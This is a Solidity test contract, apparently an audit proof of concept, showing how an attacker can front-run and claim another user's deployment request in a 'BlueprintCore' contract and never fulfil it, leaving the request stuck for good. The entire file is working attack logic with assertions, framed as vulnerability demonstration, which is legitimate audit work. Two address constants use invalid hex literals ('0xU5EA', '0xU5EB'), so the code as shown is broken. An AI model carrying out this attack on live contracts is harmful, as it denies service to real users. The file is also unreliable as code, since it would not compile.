// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_108_L05_r1 is ExhibitHarness {
    address internal constant ATTACKER = address(0xBAD);
    address internal constant USER_A = address(0xU5EA);
    address internal constant USER_B = address(0xU5EB);
    bytes32 internal constant PID_A = bytes32(uint256(0xA1));
    bytes32 internal constant PID_B = bytes32(uint256(0xB2));

    function _makeRequest(address user, bytes32 pid) internal returns (bytes32 reqID) {
        vm.prank(user);
        reqID = blueprint.createProjectIDAndDeploymentRequest(pid, "base64Proposal", "https://server.example");
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(ATTACKER);
        _victim(workerAddress);
        _protocol(address(blueprint));

        // Two users create projects + public deployment requests (unassigned)
        bytes32 reqA = _makeRequest(USER_A, PID_A);
        bytes32 reqB = _makeRequest(USER_B, PID_B);

        // Legitimate worker claims the first request: works before the attack
        vm.prank(workerAddress);
        bool okBefore = _probe(
            "workerClaimsDeployment",
            address(blueprint),
            abi.encodeCall(BlueprintCore.submitDeploymentRequest, (PID_A, reqA))
        );
        assertTrue(okBefore, "honest worker could not claim before attack");

        // Attack: malicious worker front-runs and claims the second request
        vm.startPrank(ATTACKER);
        bool ok = blueprint.submitDeploymentRequest(PID_B, reqB);
        assertTrue(ok, "attacker claim failed");
        vm.stopPrank();

        // Request is now permanently bound to the attacker, never fulfilled
        (BlueprintCore.Status st, address worker) = blueprint.requestDeploymentStatus(reqB);
        assertTrue(st == BlueprintCore.Status.Pickup, "status not Pickup");
        assertEq(worker, ATTACKER, "request not bound to attacker");

        // Honest worker can no longer claim the request: permanent DoS, no reassignment/timeout
        vm.prank(workerAddress);
        bool okAfter = _probe(
            "workerClaimsDeployment",
            address(blueprint),
            abi.encodeCall(BlueprintCore.submitDeploymentRequest, (PID_B, reqB))
        );
        assertFalse(okAfter, "operation still works");

        // Attacker never submits proof; user B's request stays stuck forever
        vm.prank(ATTACKER);
        // (deliberately no submitProofOfDeployment call)
        assertTrue(bytes(blueprint.getDeploymentProof(reqB)).length == 0, "proof should not exist");
    }
}
